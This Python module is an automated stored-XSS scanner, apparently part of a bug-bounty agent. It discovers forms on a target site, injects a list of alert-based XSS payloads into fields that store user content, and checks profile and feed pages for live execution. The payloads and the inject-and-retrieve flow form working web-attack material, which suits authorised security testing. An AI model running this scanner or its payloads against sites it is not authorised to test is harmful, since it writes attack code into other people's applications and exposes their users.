"""Stored XSS scanner with inject/retrieve flow."""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urljoin

import httpx

try:
    from agents.own_payload import PayloadTester, live_count, mark, marked_call, renders
except ModuleNotFoundError:  # run with agents/ itself on the path
    from own_payload import PayloadTester, live_count, mark, marked_call, renders

try:
    from bs4 import BeautifulSoup
except ImportError:  # pragma: no cover
    BeautifulSoup = None


STORED_PAYLOADS = [
    '<img src=x onerror=alert(document.domain)>',
    '<svg onload=alert(document.domain)>',
    '<details open ontoggle=alert(document.domain)>',
    '"><img src=x onerror=alert(document.domain)>',
    "'><svg onload=alert(document.domain)>",
    '<script>alert(document.domain)</script>',
    '<iframe src="javascript:alert(document.domain)">',
    '<body onload=alert(document.domain)>',
    '<input autofocus onfocus=alert(document.domain)>',
    '<video><source onerror=alert(document.domain)>',
]

# Common field names that store user content
STORAGE_FIELD_HINTS = [
    "name", "bio", "description", "comment", "body", "content",
    "title", "message", "text", "username", "display_name", "displayname",
    "about", "signature", "review", "feedback", "subject", "note",
]

DISPLAY_PATH_HINTS = [
    "/profile", "/user/", "/account", "/feed", "/activity",
    "/comment", "/review", "/post", "/dashboard", "/settings",
]


@dataclass
class StoragePoint:
    """Where user content is submitted."""
    submit_url: str
    submit_method: str  # POST / PUT / PATCH
    fields: dict[str, str]  # {field_name: field_type}
    auth_required: bool
    success_indicator: str


@dataclass
class DisplayPoint:
    """Where stored content is rendered."""
    display_url: str
    content_selectors: list[str]
    render_trigger: str  # page_load | click | scroll


@dataclass
class StorageMapping:
    """Pairs a storage point with its display points."""
    storage: StoragePoint
    displays: list[DisplayPoint]
    data_field: str


@dataclass
class InjectResult:
    success: bool
    status_code: int
    sanitized_on_save: bool
    response_snippet: str


@dataclass
class RetrieveResult:
    found: bool  # this payload is on the page
    live: bool  # and a browser would run it there
    display_url: str
    evidence: str


@dataclass
class StoredFinding:
    type: str = "stored"
    inject_url: str = ""
    inject_field: str = ""
    display_url: str = ""
    payload: str = ""
    sanitized_on_save: bool = False
    sanitized_on_display: bool = False
    severity: str = "P1"
    poc: str = ""
    evidence: str = ""


class StoredXSS(PayloadTester):
    """Tests stored XSS with proper inject/retrieve flow."""

    def __init__(self, base_url: str, session: httpx.Client | None = None):
        self.base_url = base_url.rstrip("/")
        self.session = session or httpx.Client(
            timeout=30,
            follow_redirects=True,
            headers={"User-Agent": "XSSHunter/2.0"},
        )

    def scan(self, mappings: list[StorageMapping] | None = None) -> list[StoredFinding]:
        """Run full inject -> retrieve flow for all known storage mappings."""
        if mappings is None:
            mappings = self.map_storage_points()
        findings: list[StoredFinding] = []
        for mapping in mappings:
            for payload in map(mark, STORED_PAYLOADS):  # an earlier or neighbouring copy must not count
                inject_result = self.inject(mapping.storage, mapping.data_field, payload)
                if not inject_result.success:
                    continue
                seen = False
                for display in mapping.displays:
                    retrieve_result = self.retrieve(display, payload)
                    seen = seen or retrieve_result.found
                    if retrieve_result.live:
                        findings.append(StoredFinding(
                            inject_url=mapping.storage.submit_url,
                            inject_field=mapping.data_field,
                            display_url=display.display_url,
                            payload=payload,
                            sanitized_on_save=inject_result.sanitized_on_save,
                            poc=f"POST {mapping.storage.submit_url} {{{mapping.data_field}: {payload!r}}}",
                            evidence=retrieve_result.evidence,
                        ))
                        break
                if not seen:
                    self.not_tested(f"where {mapping.storage.submit_url} shows {mapping.data_field}",
                                    f"accepted, but on none of the {len(mapping.displays)} display page(s) read")
        return findings

    def map_storage_points(self) -> list[StorageMapping]:
        """Discover forms on the target and infer display locations."""
        mappings: list[StorageMapping] = []
        try:
            resp = self.paced("get", self.base_url)
            resp.raise_for_status()
        except Exception as exc:
            self.not_tested(f"forms on {self.base_url}", exc)
            return mappings

        forms = self._extract_forms(resp.text, resp.url)
        for action, method, fields in forms:
            storage_fields = {
                name: ftype for name, ftype in fields.items()
                if any(hint in name.lower() for hint in STORAGE_FIELD_HINTS)
            }
            if not storage_fields:
                continue
            sp = StoragePoint(
                submit_url=action,
                submit_method=method.upper(),
                fields=fields,
                auth_required=False,
                success_indicator="200",
            )
            displays = self._infer_display_points(action)
            for data_field in storage_fields:
                mappings.append(StorageMapping(storage=sp, displays=displays, data_field=data_field))
        return mappings

    def inject(self, storage_point: StoragePoint, field: str, payload: str) -> InjectResult:
        """Submit payload to a storage point."""
        data = dict(storage_point.fields)
        data[field] = payload
        try:
            method = storage_point.submit_method.upper()
            if method in ("POST", "PUT", "PATCH"):
                resp = self.paced(method.lower(), storage_point.submit_url, data=data)
            else:
                resp = self.paced("get", storage_point.submit_url, params=data)
        except Exception as exc:
            self.not_tested(f"{field} at {storage_point.submit_url}: {payload[:60]}", exc)
            return InjectResult(success=False, status_code=0, sanitized_on_save=False, response_snippet=str(exc))

        snippet = resp.text[:500]
        sanitized = marked_call(payload) in resp.text and payload not in resp.text
        if resp.status_code >= 400:
            self.not_tested(f"{field} at {storage_point.submit_url}: {payload[:60]}", f"refused with HTTP {resp.status_code}")
        return InjectResult(
            success=resp.status_code < 400,
            status_code=resp.status_code,
            sanitized_on_save=sanitized,
            response_snippet=snippet,
        )

    def retrieve(self, display_point: DisplayPoint, payload: str) -> RetrieveResult:
        """Read the display point and check if this payload is there, and live."""
        try:
            resp = self.paced("get", display_point.display_url)
            resp.raise_for_status()
        except Exception as exc:
            self.not_tested(f"display page {display_point.display_url}", exc)
            return RetrieveResult(found=False, live=False, display_url=display_point.display_url, evidence="")

        live = renders(resp) and live_count(resp.text, payload) > 0
        found = live or marked_call(payload) in resp.text
        evidence = self._snippet(resp.text, marked_call(payload)) if found else ""
        return RetrieveResult(found=found, live=live, display_url=display_point.display_url, evidence=evidence)

    def _extract_forms(self, html_text: str, base_url) -> list[tuple[str, str, dict]]:
        forms = []
        if BeautifulSoup:
            soup = BeautifulSoup(html_text, "html.parser")
            for form in soup.find_all("form"):
                action = urljoin(str(base_url), form.get("action", ""))
                method = form.get("method", "get")
                fields = {inp.get("name", ""): inp.get("type", "text")
                          for inp in form.find_all(["input", "textarea"])
                          if inp.get("name")}
                forms.append((action, method, fields))
        return forms

    def _infer_display_points(self, submit_url: str) -> list[DisplayPoint]:
        displays = []
        for hint in DISPLAY_PATH_HINTS:
            candidate = urljoin(self.base_url, hint)
            displays.append(DisplayPoint(display_url=candidate, content_selectors=["*"], render_trigger="page_load"))
        return displays

    def _snippet(self, text: str, value: str, radius: int = 80) -> str:
        idx = text.find(value)
        if idx < 0:
            return text[:radius * 2]
        return text[max(0, idx - radius): idx + len(value) + radius].replace("\n", "\\n")
